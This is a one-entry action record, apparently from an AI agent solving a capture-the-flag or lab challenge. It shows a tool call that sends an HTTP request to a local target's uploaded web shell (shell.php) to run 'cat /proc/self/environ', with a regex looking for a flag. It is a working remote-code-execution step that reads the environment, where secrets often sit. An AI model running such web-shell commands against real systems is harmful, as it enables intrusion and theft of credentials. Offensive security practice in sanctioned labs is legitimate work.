# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"keyword":"FLAG","regexp-match":"(flag|FLAG)\\{[^}]*\\}|cat /proc/self/environ","url":"http://127.0.0.1:32839/upload/shell.php?c=cat+/proc/self/environ"},"identifier":"rce_read_environ"}
```

